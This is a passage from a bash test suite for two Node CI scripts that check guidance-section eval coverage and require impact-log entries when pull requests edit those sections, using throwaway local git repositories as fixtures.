        && grep -qF -- "--skills-evals" <<<"$badarg_out" \
        && grep -qF -- "requires a value" <<<"$badarg_out"; then
        pass "guidance coverage: --skills-evals immediately followed by another flag is rejected, not silently used as a path"
    else
        fail "guidance coverage: --skills-evals immediately followed by another flag is rejected, not silently used as a path — got exit $badarg_rc: $(echo "$badarg_out" | tr '\n' ' ')"
    fi

    # 15b. arg() must also reject a MISSING value — the flag given as the
    #      very last argument, with nothing after it — for both
    #      --skills-evals and --repo-root. RED before this fix: `val`
    #      is `undefined` there, which the old guard's
    #      `val !== undefined && val.startsWith("--")` treated as "no value
    #      given, fall back to the default" rather than an error, so
    #      `--check-bytes --skills-evals` silently ran with fixture
    #      verification off and `--repo-root` alone silently audited the
    #      real repo tree instead of the test fixture.
    local se_last_out se_last_rc=0
    se_last_out=$(node "$script" --repo-root "$root/clean" --check-bytes --skills-evals 2>&1) || se_last_rc=$?
    if [[ "$se_last_rc" == 2 ]] \
        && grep -qF -- "--skills-evals" <<<"$se_last_out" \
        && grep -qF -- "requires a value" <<<"$se_last_out"; then
        pass "guidance coverage: --skills-evals as the last argument (no value) is rejected, not silently defaulted"
    else
        fail "guidance coverage: --skills-evals as the last argument (no value) is rejected, not silently defaulted — got exit $se_last_rc: $(echo "$se_last_out" | tr '\n' ' ')"
    fi

    local rr_last_out rr_last_rc=0
    rr_last_out=$(node "$script" --repo-root 2>&1) || rr_last_rc=$?
    if [[ "$rr_last_rc" == 2 ]] \
        && grep -qF -- "--repo-root" <<<"$rr_last_out" \
        && grep -qF -- "requires a value" <<<"$rr_last_out"; then
        pass "guidance coverage: --repo-root as the last argument (no value) is rejected, not silently auditing the real repo"
    else
        fail "guidance coverage: --repo-root as the last argument (no value) is rejected, not silently auditing the real repo — got exit $rr_last_rc: $(echo "$rr_last_out" | tr '\n' ' ')"
    fi

    # 15c. arg() must also reject an EMPTY STRING value — `""` starts with
    #      neither nothing nor "--", so it slipped through both the old
    #      undefined check and the flag-like check.
    local se_empty_out se_empty_rc=0
    se_empty_out=$(node "$script" --repo-root "$root/clean" --skills-evals "" --check-bytes 2>&1) || se_empty_rc=$?
    if [[ "$se_empty_rc" == 2 ]] \
        && grep -qF -- "--skills-evals" <<<"$se_empty_out" \
        && grep -qF -- "requires a value" <<<"$se_empty_out"; then
        pass "guidance coverage: --skills-evals given an empty string is rejected, not silently used as a path"
    else
        fail "guidance coverage: --skills-evals given an empty string is rejected, not silently used as a path — got exit $se_empty_rc: $(echo "$se_empty_out" | tr '\n' ' ')"
    fi

    local rr_empty_out rr_empty_rc=0
    rr_empty_out=$(node "$script" --repo-root "" 2>&1) || rr_empty_rc=$?
    if [[ "$rr_empty_rc" == 2 ]] \
        && grep -qF -- "--repo-root" <<<"$rr_empty_out" \
        && grep -qF -- "requires a value" <<<"$rr_empty_out"; then
        pass "guidance coverage: --repo-root given an empty string is rejected, not silently auditing the real repo"
    else
        fail "guidance coverage: --repo-root given an empty string is rejected, not silently auditing the real repo — got exit $rr_empty_rc: $(echo "$rr_empty_out" | tr '\n' ' ')"
    fi

    # 16. Heading text comes from the inline token's content, not a regex
    #     over the raw source line — `## Closed Form ##` (a trailing closing
    #     sequence, stripped by CommonMark) and a 3-space-indented heading
    #     (leading whitespace, also legal ATX syntax) must recover the same
    #     text markdown-it itself parsed, not raw source bytes.
    guidance_fixture heading_text_edge_cases \
'## Closed Form ##
text

   ## Indented Heading
more text
' \
'- id: closed-form
  heading: Closed Form
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 10

- id: indented-heading
  heading: Indented Heading
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 10
'
    assert_guidance heading_text_edge_cases 0 '2 gap · 0 skipped · 0 covered' \
        "guidance coverage: heading text is recovered from the inline token — closing hashes stripped, leading indentation ignored"

    # --fail-on-gap: a clean tree with a gap row exits 0 by default and 1
    # under --fail-on-gap.
    assert_guidance clean 1 "1 row(s) are gap" \
        "guidance coverage: --fail-on-gap turns a gap count into a failure" \
        --fail-on-gap

    unset -f guidance_fixture
    unset -f assert_guidance
}

test_check_guidance_touch() {
    echo ""
    echo "=== Test: check-guidance-touch.js (docs/guidance-impact.md touch gate) ==="

    local script="$REPO_ROOT/scripts/check-guidance-touch.js"

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" || ! -d "$REPO_ROOT/node_modules/markdown-it" ]]; then
        fail "guidance touch: node_modules/yaml or node_modules/markdown-it is missing — run \`npm ci\` first"
        return
    fi

    local root="$TEST_DIR/guidance-touch"
    rm -rf "$root"
    mkdir -p "$root"

    # A minimal but REAL docs/guidance-impact.md — same boilerplate shape as
    # the real file, fenced example included, so the fenced "- Eval:" line in
    # "## Entry format" is on hand to prove it is never mistaken for a real
    # entry (only a dated "## YYYY-MM-DD — <id> — <type>" heading is).
    local impact_stub='# guidance-impact.md — test fixture

## Entry format

```
## YYYY-MM-DD — <section-id> — <create|edit|rename|remove|rejected>
- Eval: the result
```
'

    # touch_repo_init <name> <base.md> <eval-coverage.yml> [impact-entry] — a
    # fresh git repo at $root/<name> with one commit: the given base.md and
    # manifest, plus the impact stub above with the optional entry already in
    # it (for fixtures that need a PRE-EXISTING dated entry at base) or none
    # at all. Echoes the base sha.
    touch_repo_init() {
        local dir="$root/$1"
        rm -rf "$dir"
        mkdir -p "$dir/agents-md/sections" "$dir/docs"
        git -C "$dir" init -q >/dev/null
        printf '%s' "$2" > "$dir/agents-md/base.md"
        printf '%s' "$3" > "$dir/agents-md/eval-coverage.yml"
        printf '%s%s' "$impact_stub" "${4:-}" > "$dir/docs/guidance-impact.md"
        git -C "$dir" -c user.name=test -c user.email=test@localhost add -A
        git -C "$dir" -c user.name=test -c user.email=test@localhost commit -q -m base
        git -C "$dir" rev-parse HEAD
    }

    # touch_commit <dir> <label> <base.md> <eval-coverage.yml> [impact-entry]
    # — overwrites base.md and the manifest, optionally adds a new entry to
    # guidance-impact.md, commits, and echoes the new sha. The new entry is
    # inserted right after the fixed boilerplate — ahead of any entry a prior
    # commit already added — matching the real file's own "newest first"
    # ordering (see its header) rather than piling entries up at the bottom.
    touch_commit() {
        local dir="$1" label="$2"
        printf '%s' "$3" > "$dir/agents-md/base.md"
        printf '%s' "$4" > "$dir/agents-md/eval-coverage.yml"
        if [[ -n "${5:-}" ]]; then
            local current rest
            current=$(cat "$dir/docs/guidance-impact.md"; printf x)
            current="${current%x}"
            rest="${current#"$impact_stub"}"
            printf '%s%s%s' "$impact_stub" "$5" "$rest" > "$dir/docs/guidance-impact.md"
        fi
        git -C "$dir" -c user.name=test -c user.email=test@localhost add -A
        git -C "$dir" -c user.name=test -c user.email=test@localhost commit -q -m "$label"
        git -C "$dir" rev-parse HEAD
    }

    # write_event <base sha> <head sha> <out file>
    write_event() {
        printf '{"pull_request": {"base": {"sha": "%s"}, "head": {"sha": "%s"}}}' "$1" "$2" > "$3"
    }

    # assert_touch <event json> <repo dir> <expected exit> <expected substring> <label>
    assert_touch() {
        local event="$1" repo="$2" want_exit="$3" want_substr="$4" label="$5"
        local out rc=0
        out=$(GITHUB_EVENT_PATH="$event" node "$script" --repo-root "$repo" 2>&1) || rc=$?
        if [[ "$rc" == "$want_exit" ]] && grep -qF -- "$want_substr" <<<"$out"; then
            pass "$label"
        else
            fail "$label — expected exit $want_exit containing '$want_substr'; got exit $rc: $(echo "$out" | tr '\n' ' ')"
        fi
    }

    local base_manifest='- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  status: gap
  bytes: 1

- id: heading-two
  heading: Heading Two
  file: agents-md/base.md
  status: gap
  bytes: 1
'
    local base_body='## Heading One
original body

## Heading Two
untouched body
'

    # 1. An edited extent with no entry at all — the gate's main job.
    local dir1="$root/no_entry" base1 head1 event1
    base1=$(touch_repo_init no_entry "$base_body" "$base_manifest")
    head1=$(touch_commit "$dir1" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest")
    event1="$TEST_DIR/touch-event-1.json"
    write_event "$base1" "$head1" "$event1"
    assert_touch "$event1" "$dir1" 1 'section "heading-one" changed but has no new entry' \
        "guidance touch: an edited extent with no entry fails, naming the id"

    # 2. An entry whose Eval: line is "none" while the manifest row is
    #    "gap" — legal, per the entry format's own rule.
    local dir2="$root/none_gap" base2 head2 event2
    base2=$(touch_repo_init none_gap "$base_body" "$base_manifest")
    head2=$(touch_commit "$dir2" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: none — no fixture yet
')
    event2="$TEST_DIR/touch-event-2.json"
    write_event "$base2" "$head2" "$event2"
    assert_touch "$event2" "$dir2" 0 'all have a sufficient' \
        "guidance touch: an entry with Eval: none passes while the row is gap"

    # 3. The same "none" entry, but the row is "covered" — illegal; "none" is
    #    legal only while gap.
    local covered_manifest='- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  status: covered
  fixture: evals/guidance/heading-one/
  bytes: 1

- id: heading-two
  heading: Heading Two
  file: agents-md/base.md
  status: gap
  bytes: 1
'
    local dir3="$root/none_covered" base3 head3 event3
    base3=$(touch_repo_init none_covered "$base_body" "$covered_manifest")
    head3=$(touch_commit "$dir3" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$covered_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: none — no fixture yet
')
    event3="$TEST_DIR/touch-event-3.json"
    write_event "$base3" "$head3" "$event3"
    assert_touch "$event3" "$dir3" 1 'is insufficient' \
        "guidance touch: an entry with Eval: none fails while the row is covered"

    # 4. An entry with a real result — always sufficient, whatever the row's
    #    status.
    local dir4="$root/result" base4 head4 event4
    base4=$(touch_repo_init result "$base_body" "$covered_manifest")
    head4=$(touch_commit "$dir4" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$covered_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: exit 0, section 7.0/8 vs none 4.3/8, n=3, model, report link
')
    event4="$TEST_DIR/touch-event-4.json"
    write_event "$base4" "$head4" "$event4"
    assert_touch "$event4" "$dir4" 0 'all have a sufficient' \
        "guidance touch: an entry with a real result passes regardless of row status"

    # 5. The heading is reworded and the manifest row is updated in the same
    #    commit; the BODY is unchanged. No entry required — a rename alone is
    #    not a touch.
    local dir5="$root/rename_only" base5 head5 event5
    base5=$(touch_repo_init rename_only "$base_body" "$base_manifest")
    head5=$(touch_commit "$dir5" rename '## Heading One Renamed
original body

## Heading Two
untouched body
' '- id: heading-one
  heading: Heading One Renamed
  file: agents-md/base.md
  status: gap
  bytes: 1

- id: heading-two
  heading: Heading Two
  file: agents-md/base.md
  status: gap
  bytes: 1
')
    event5="$TEST_DIR/touch-event-5.json"
    write_event "$base5" "$head5" "$event5"
    assert_touch "$event5" "$dir5" 0 'nothing to require' \
        "guidance touch: a rename with the row updated and the body unchanged needs no entry"

    # 6. Same rename, but the BODY changed too — an entry is required, and
    #    ABSENT until one is added (the "until" half of the issue's case).
    local dir6="$root/rename_and_body" base6 head6 head6b event6 event6b
    base6=$(touch_repo_init rename_and_body "$base_body" "$base_manifest")
    head6=$(touch_commit "$dir6" rename-and-edit '## Heading One Renamed
DIFFERENT body

## Heading Two
untouched body
' '- id: heading-one
  heading: Heading One Renamed
  file: agents-md/base.md
  status: gap
  bytes: 1

- id: heading-two
  heading: Heading Two
  file: agents-md/base.md
  status: gap
  bytes: 1
')
    event6="$TEST_DIR/touch-event-6.json"
    write_event "$base6" "$head6" "$event6"
    assert_touch "$event6" "$dir6" 1 'section "heading-one" changed but has no new entry' \
        "guidance touch: a rename with a body change still requires an entry"

    head6b=$(touch_commit "$dir6" add-entry '## Heading One Renamed
DIFFERENT body

## Heading Two
untouched body
' '- id: heading-one
  heading: Heading One Renamed
  file: agents-md/base.md
  status: gap
  bytes: 1

- id: heading-two
  heading: Heading Two
  file: agents-md/base.md
  status: gap
  bytes: 1
' '
---

## 2026-09-04 — heading-one — rename
- Eval: none — no fixture yet
')
    event6b="$TEST_DIR/touch-event-6b.json"
    write_event "$base6" "$head6b" "$event6b"
    assert_touch "$event6b" "$dir6" 0 'all have a sufficient' \
        "guidance touch: adding the entry clears the failure for the same rename+body change"

    # 7. A section removed entirely, in three steps: no entry at all (fails,
    #    the plain "no new entry" message), an entry of the WRONG type
    #    (fails too, but with the more specific "not typed remove" message —
    #    proving the entry must be typed "remove", not merely present), then
    #    a "remove"-typed entry (passes).
    local dir7="$root/removed" base7 head7 head7b head7c event7 event7b event7c
    base7=$(touch_repo_init removed "$base_body" "$base_manifest")
    local removed_manifest='- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  status: gap
  bytes: 1
'
    head7=$(touch_commit "$dir7" remove-section '## Heading One
original body
' "$removed_manifest")
    event7="$TEST_DIR/touch-event-7.json"
    write_event "$base7" "$head7" "$event7"
    assert_touch "$event7" "$dir7" 1 'section "heading-two" changed but has no new entry' \
        "guidance touch: a removed section with no entry at all fails"

    head7b=$(touch_commit "$dir7" add-wrong-type-entry '## Heading One
original body
' "$removed_manifest" '
---

## 2026-09-04 — heading-two — edit
- Eval: exempt (skipped row)
')
    event7b="$TEST_DIR/touch-event-7b.json"
    write_event "$base7" "$head7b" "$event7b"
    assert_touch "$event7b" "$dir7" 1 'none of its new docs/guidance-impact.md entries is typed "remove"' \
        "guidance touch: a removed section with a wrongly-typed entry still fails"

    head7c=$(touch_commit "$dir7" add-remove-entry '## Heading One
original body
' "$removed_manifest" '
---

## 2026-09-04 — heading-two — remove
- Eval: exempt (skipped row)
')
    event7c="$TEST_DIR/touch-event-7c.json"
    write_event "$base7" "$head7c" "$event7c"
    assert_touch "$event7c" "$dir7" 0 'all have a sufficient' \
        "guidance touch: a removed section with a remove entry passes"

    # 8. A diff that touches neither base.md/sections content nor the
    #    manifest — an unrelated file changed. No entry required, and
    #    docs/guidance-impact.md is not even consulted.
    local dir8="$root/untouched" base8 head8 event8
    base8=$(touch_repo_init untouched "$base_body" "$base_manifest")
    printf 'unrelated\n' > "$dir8/README.md"
    git -C "$dir8" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir8" -c user.name=test -c user.email=test@localhost commit -q -m unrelated
    head8=$(git -C "$dir8" rev-parse HEAD)
    event8="$TEST_DIR/touch-event-8.json"
    write_event "$base8" "$head8" "$event8"
    assert_touch "$event8" "$dir8" 0 'nothing to require' \
        "guidance touch: a diff touching no section passes without consulting the impact file"

    # 9. B1: docs/guidance-impact.md itself is missing at head, AND a section
    #    was touched. Exit 1 (fixable: merge/rebase onto the base branch,
    #    then add an entry), never exit 2 — the check DID run and DID find
    #    something to require. This used to be a hard exit 2 naming "must be
    #    created", which is the wrong remedy whenever the file already lives
    #    on the base branch (see this fixture's siblings below, which fork
    #    BEFORE the file existed at all).
    local dir9="$root/no_impact_file" base9 head9 event9
    base9=$(touch_repo_init no_impact_file "$base_body" "$base_manifest")
    printf '%s' '## Heading One
CHANGED body

## Heading Two
untouched body
' > "$dir9/agents-md/base.md"
    rm -f "$dir9/docs/guidance-impact.md"
    git -C "$dir9" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir9" -c user.name=test -c user.email=test@localhost commit -q -m drop-impact-file
    head9=$(git -C "$dir9" rev-parse HEAD)
    event9="$TEST_DIR/touch-event-9.json"
    write_event "$base9" "$head9" "$event9"
    assert_touch "$event9" "$dir9" 1 'does not exist yet at head' \
        "guidance touch: B1 docs/guidance-impact.md missing at head with a real touch is exit 1 (fixable), never exit 2"

    # 10. No $GITHUB_EVENT_PATH at all — refused, not a silent pass.
    local dir10="$root/no_event" base10 head10
    base10=$(touch_repo_init no_event "$base_body" "$base_manifest")
    head10=$(touch_commit "$dir10" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest")
    local no_event_out no_event_rc=0
    no_event_out=$(env -u GITHUB_EVENT_PATH node "$script" --repo-root "$dir10" 2>&1) || no_event_rc=$?
    if [[ "$no_event_rc" == 2 ]] && grep -qF -- "GITHUB_EVENT_PATH is not set" <<<"$no_event_out"; then
        pass "guidance touch: no \$GITHUB_EVENT_PATH is refused, not a silent pass"
    else
        fail "guidance touch: no \$GITHUB_EVENT_PATH is refused, not a silent pass — got exit $no_event_rc: $(echo "$no_event_out" | tr '\n' ' ')"
    fi

    # 11. THE BLOCKER (B1): a two-dot diff straight against base.sha reads
    #     whatever main has advanced to by event time, not the PR's fork
    #     point. main advances past the fork point with its OWN edit to
    #     heading-two and its OWN entry; the PR branch, forked BEFORE that,
    #     edits heading-one instead, with its own entry. Diffing base.sha
    #     (main's tip) straight against head.sha makes heading-two look
    #     touched by this PR too — it was not, and the PR's entry does not
    #     cover it. Fixed by diffing from `git merge-base base.sha head.sha`.
    local dir11="$root/divergent"
    rm -rf "$dir11"
    mkdir -p "$dir11/agents-md/sections" "$dir11/docs"
    git -C "$dir11" init -q >/dev/null
    printf '%s' "$base_body" > "$dir11/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir11/agents-md/eval-coverage.yml"
    printf '%s' "$impact_stub" > "$dir11/docs/guidance-impact.md"
    git -C "$dir11" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir11" -c user.name=test -c user.email=test@localhost commit -q -m fork-point
    git -C "$dir11" branch -q pr-branch

    # main advances: edits heading-two, with its own entry.
    printf '%s' '## Heading One
original body

## Heading Two
CHANGED body by main
' > "$dir11/agents-md/base.md"
    git -C "$dir11" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir11" -c user.name=test -c user.email=test@localhost commit -q -m main-edit
    printf '\n---\n\n## 2026-09-04 — heading-two — edit\n- Eval: none — no fixture yet\n' \
        >> "$dir11/docs/guidance-impact.md"
    git -C "$dir11" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir11" -c user.name=test -c user.email=test@localhost commit -q -m main-entry
    local main_sha
    main_sha=$(git -C "$dir11" rev-parse HEAD)

    # the PR branch, forked BEFORE main's edit: edits heading-one instead.
    # Heading Two stays at exactly $base_body's original text — untouched by
    # this branch — so the only correct diff base is the fork point, not
    # main's tip where heading-two already reads differently.
    git -C "$dir11" checkout -q pr-branch
    printf '%s' '## Heading One
CHANGED body by pr

## Heading Two
untouched body
' > "$dir11/agents-md/base.md"
    git -C "$dir11" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir11" -c user.name=test -c user.email=test@localhost commit -q -m pr-edit
    local pr_sha_no_entry
    pr_sha_no_entry=$(git -C "$dir11" rev-parse HEAD)
    printf '\n---\n\n## 2026-09-04 — heading-one — edit\n- Eval: none — no fixture yet\n' \
        >> "$dir11/docs/guidance-impact.md"
    git -C "$dir11" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir11" -c user.name=test -c user.email=test@localhost commit -q -m pr-entry
    local pr_sha_with_entry
    pr_sha_with_entry=$(git -C "$dir11" rev-parse HEAD)

    local event11="$TEST_DIR/touch-event-11.json"
    write_event "$main_sha" "$pr_sha_with_entry" "$event11"
    assert_touch "$event11" "$dir11" 0 'all have a sufficient' \
        "guidance touch: base.sha diffed from the merge-base, not main's advanced tip — a sibling edit on main needs no entry from this PR"

    local event11b="$TEST_DIR/touch-event-11b.json"
    write_event "$main_sha" "$pr_sha_no_entry" "$event11b"
    local out11b rc11b=0
    out11b=$(GITHUB_EVENT_PATH="$event11b" node "$script" --repo-root "$dir11" 2>&1) || rc11b=$?
    if [[ "$rc11b" == 1 ]] && grep -qF -- 'section "heading-one" changed but has no new entry' <<<"$out11b" \
            && ! grep -qF -- 'heading-two' <<<"$out11b"; then
        pass "guidance touch: the same divergent history without the PR's own entry fails naming only heading-one, not main's heading-two"
    else
        fail "guidance touch: expected exit 1 naming only heading-one, not heading-two — got exit $rc11b: $(echo "$out11b" | tr '\n' ' ')"
    fi

    # 12. A merge-base that cannot be resolved (an unfetched sha) is a named
    #     exit-2 error, not a raw spawn failure.
    local event12="$TEST_DIR/touch-event-12.json"
    write_event "0000000000000000000000000000000000000000" "$pr_sha_with_entry" "$event12"
    assert_touch "$event12" "$dir11" 2 'git merge-base' \
        "guidance touch: an unresolvable base sha fails merge-base with a named exit-2 error"

    # 13. S1: base already has "## 2026-09-04 — heading-one — edit". The PR
    #     edits heading-one AGAIN and adds a second, legitimately new entry
    #     with the EXACT SAME heading text. A Set of base headings would drop
    #     BOTH occurrences (the text is already "seen"), reporting no new
    #     entry at all; comparing per-heading COUNTS (head has 2, base has 1)
    #     finds the one genuinely added.
    local dup_first_entry='
---

## 2026-09-04 — heading-one — edit
- Eval: exempt (skipped row)
'
    local dir13="$root/dup_heading" base13 head13 event13
    base13=$(touch_repo_init dup_heading "$base_body" "$base_manifest" "$dup_first_entry")
    head13=$(touch_commit "$dir13" edit-again '## Heading One
CHANGED body again

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: exit 0, section 7.0/8 vs none 4.3/8, n=3, model, report link
')
    event13="$TEST_DIR/touch-event-13.json"
    write_event "$base13" "$head13" "$event13"
    assert_touch "$event13" "$dir13" 0 'all have a sufficient' \
        "guidance touch: a second same-day entry with the same heading text as one already at base still counts as added"

    # 14. S4b (the mirror of #13): base already has the SAME entry, but the
    #     PR does NOT add a new one — it only edits the section again. A
    #     buggy addedEntries that returned every head entry regardless of
    #     base (rather than a true set/count difference) would let this
    #     stale, already-existing entry stand in for a new one and pass.
    local dir14="$root/stale_entry_reused" base14 head14 event14
    base14=$(touch_repo_init stale_entry_reused "$base_body" "$base_manifest" "$dup_first_entry")
    head14=$(touch_commit "$dir14" edit-no-new-entry '## Heading One
CHANGED body, no new entry

## Heading Two
untouched body
' "$base_manifest")
    event14="$TEST_DIR/touch-event-14.json"
    write_event "$base14" "$head14" "$event14"
    assert_touch "$event14" "$dir14" 1 'section "heading-one" changed but has no new entry' \
        "guidance touch: a pre-existing base entry is not reused as if it were new"

    # 15. S2: two sections sharing the exact same heading TEXT across two
    #     different files (base.md's "## Security" and
    #     sections/python.md's "## Security") must not collide. Only
    #     base.md's Security section is edited; sections/python.md's is
    #     untouched and no entry is added. Keying the heading maps by text
    #     alone would resolve BOTH ids to whichever file's heading object was
    #     inserted into the map last, comparing the WRONG file's (unchanged)
    #     body and missing the real edit entirely (a false green).
    local dir15="$root/same_heading_diff_file"
    rm -rf "$dir15"
    mkdir -p "$dir15/agents-md/sections" "$dir15/docs"
    git -C "$dir15" init -q >/dev/null
    local security_manifest='- id: security-base
  heading: Security
  file: agents-md/base.md
  status: gap
  bytes: 1

- id: security-python
  heading: Security
  file: agents-md/sections/python.md
  status: gap
  bytes: 1
'
    printf '%s' '## Security
original security base body
' > "$dir15/agents-md/base.md"
    printf '%s' '## Security
original security python body
' > "$dir15/agents-md/sections/python.md"
    printf '%s' "$security_manifest" > "$dir15/agents-md/eval-coverage.yml"
    printf '%s' "$impact_stub" > "$dir15/docs/guidance-impact.md"
    git -C "$dir15" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir15" -c user.name=test -c user.email=test@localhost commit -q -m base
    local base15
    base15=$(git -C "$dir15" rev-parse HEAD)

    printf '%s' '## Security
CHANGED security base body
' > "$dir15/agents-md/base.md"
    git -C "$dir15" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir15" -c user.name=test -c user.email=test@localhost commit -q -m edit-base-security
    local head15
    head15=$(git -C "$dir15" rev-parse HEAD)

    local event15="$TEST_DIR/touch-event-15.json"
    write_event "$base15" "$head15" "$event15"
    assert_touch "$event15" "$dir15" 1 'section "security-base" changed but has no new entry' \
        "guidance touch: two ids sharing one heading text across two files are kept apart by file"

    # 16. S4a: the fenced example in a REAL docs/guidance-impact.md illustrates
    #     the entry format with the placeholder date "YYYY-MM-DD", which the
    #     date regex rejects on its own — so that fixture never actually
    #     exercised fence-skipping. Here the fence holds a REAL dated entry
    #     for the touched id; only the markdown-it token-type check (a
    #     `fence` token is never an `inline` heading/list-item pair) can tell
    #     it apart from a genuine entry.
    local dir16="$root/fenced_real_entry" base16 head16 event16
    base16=$(touch_repo_init fenced_real_entry "$base_body" "$base_manifest")
    head16=$(touch_commit "$dir16" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

Example (illustrative only, inside a fence — not a real entry):

```
## 2026-09-04 — heading-one — edit
- Eval: exempt (skipped row)
```
')
    event16="$TEST_DIR/touch-event-16.json"
    write_event "$base16" "$head16" "$event16"
    assert_touch "$event16" "$dir16" 1 'section "heading-one" changed but has no new entry' \
        "guidance touch: a REAL dated entry inside a fenced code block is never mistaken for a real entry"

    # 17. S4c(a): an entry typed to something that is not one of ENTRY_TYPES
    #     is named specifically, not silently dropped into a generic "no new
    #     entry" message.
    local dir17="$root/bogus_type" base17 head17 event17
    base17=$(touch_repo_init bogus_type "$base_body" "$base_manifest")
    head17=$(touch_commit "$dir17" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — bogus
- Eval: exempt (skipped row)
')
    event17="$TEST_DIR/touch-event-17.json"
    write_event "$base17" "$head17" "$event17"
    assert_touch "$event17" "$dir17" 1 'unrecognized type "bogus"' \
        "guidance touch: an entry typed to an unrecognized value is named, not silently dropped"

    # 18. S4c(b): a manifest row whose heading text resolves at NEITHER base
    #     nor head (stale — check-guidance-coverage.js's job, per this
    #     script's own comment) is silently skipped, even though the file's
    #     real content did change.
    local stale_manifest='- id: stale-id
  heading: No Such Heading
  file: agents-md/base.md
  status: gap
  bytes: 1
'
    local dir18="$root/stale_row" base18 head18 event18
    base18=$(touch_repo_init stale_row '## Heading One
original
' "$stale_manifest")
    head18=$(touch_commit "$dir18" edit '## Heading One
changed
' "$stale_manifest")
    event18="$TEST_DIR/touch-event-18.json"
    write_event "$base18" "$head18" "$event18"
    assert_touch "$event18" "$dir18" 0 'nothing to require' \
        "guidance touch: a stale manifest row (heading resolves nowhere) is silently skipped, not reported"

    # 19. S4c(c): a brand-new manifest row (present at head, absent at base)
    #     whose heading does not actually exist in the file at head is not
    #     treated as a checkable "create" — that defect belongs to
    #     check-guidance-coverage.js, not this script.
    local dir19="$root/phantom_create"
    rm -rf "$dir19"
    mkdir -p "$dir19/agents-md/sections" "$dir19/docs"
    git -C "$dir19" init -q >/dev/null
    printf '%s' '## Heading One
original
' > "$dir19/agents-md/base.md"
    printf '[]\n' > "$dir19/agents-md/eval-coverage.yml"
    printf '%s' "$impact_stub" > "$dir19/docs/guidance-impact.md"
    git -C "$dir19" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir19" -c user.name=test -c user.email=test@localhost commit -q -m base
    local base19
    base19=$(git -C "$dir19" rev-parse HEAD)
    printf '%s' '- id: phantom-id
  heading: Phantom Heading
  file: agents-md/base.md
  status: gap
  bytes: 1
' > "$dir19/agents-md/eval-coverage.yml"
    git -C "$dir19" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir19" -c user.name=test -c user.email=test@localhost commit -q -m add-phantom-row
    local head19
    head19=$(git -C "$dir19" rev-parse HEAD)
    local event19="$TEST_DIR/touch-event-19.json"
    write_event "$base19" "$head19" "$event19"
    assert_touch "$event19" "$dir19" 0 'nothing to require' \
        "guidance touch: a new manifest row whose heading does not exist at head is not a checkable create"

    # 20. S4c(d): a push event's file (no pull_request key) is refused — but
    #     with a message that does NOT claim "no event file", since the file
    #     is right there and parses fine; it is simply the wrong event shape.
    local event20="$TEST_DIR/touch-event-20.json"
    printf '{"ref": "refs/heads/main", "before": "%s", "after": "%s", "commits": []}' \
        "0000000000000000000000000000000000000000" "1111111111111111111111111111111111111111" \
        > "$event20"
    local out20 rc20=0
    out20=$(GITHUB_EVENT_PATH="$event20" node "$script" --repo-root "$dir1" 2>&1) || rc20=$?
    if [[ "$rc20" == 2 ]] && grep -qF -- "not a pull_request event" <<<"$out20" \
            && ! grep -qF -- "no event file" <<<"$out20"; then
        pass "guidance touch: a push event's file is refused without claiming 'no event file'"
    else
        fail "guidance touch: a push event's file should be refused (exit 2) naming 'not a pull_request event', never 'no event file' — got exit $rc20: $(echo "$out20" | tr '\n' ' ')"
    fi

    # 21. S5: an entry with NO "- Eval:" bullet at all must not fall into the
    #     none/gap insufficiency message — that message is self-refuting when
    #     there is no Eval: line to judge against "none" in the first place.
    local dir21="$root/no_eval_bullet" base21 head21 event21
    base21=$(touch_repo_init no_eval_bullet "$base_body" "$base_manifest")
    head21=$(touch_commit "$dir21" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — edit
- Motivation: no Eval bullet at all
')
    event21="$TEST_DIR/touch-event-21.json"
    write_event "$base21" "$head21" "$event21"
    assert_touch "$event21" "$dir21" 1 'no "- Eval:" bullet at all' \
        "guidance touch: an entry with no Eval: bullet at all gets its own message, not the none/gap one"

    # 22. N2: only "remove" was type-checked. A "rejected" entry records a
    #     proposal that did NOT land this way, so it must not, by itself,
    #     satisfy an edit touch.
    local dir22="$root/rejected_type" base22 head22 event22
    base22=$(touch_repo_init rejected_type "$base_body" "$base_manifest")
    head22=$(touch_commit "$dir22" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — rejected
- Eval: exempt (skipped row)
')
    event22="$TEST_DIR/touch-event-22.json"
    write_event "$base22" "$head22" "$event22"
    assert_touch "$event22" "$dir22" 1 'does not satisfy' \
        "guidance touch: a rejected-typed entry does not satisfy an edit touch"

    # 23. N3: "exempt (skipped row)" is legal only while the manifest row is
    #     actually "skipped" — not accepted unconditionally on any row — and
    #     an Eval: line that is none of the three documented forms (a bare
    #     placeholder like "TBD") is insufficient, whatever the row status.
    local dir23="$root/exempt_not_skipped" base23 head23 event23
    base23=$(touch_repo_init exempt_not_skipped "$base_body" "$base_manifest")
    head23=$(touch_commit "$dir23" edit '## Heading One
CHANGED body

## Heading Two
untouched body
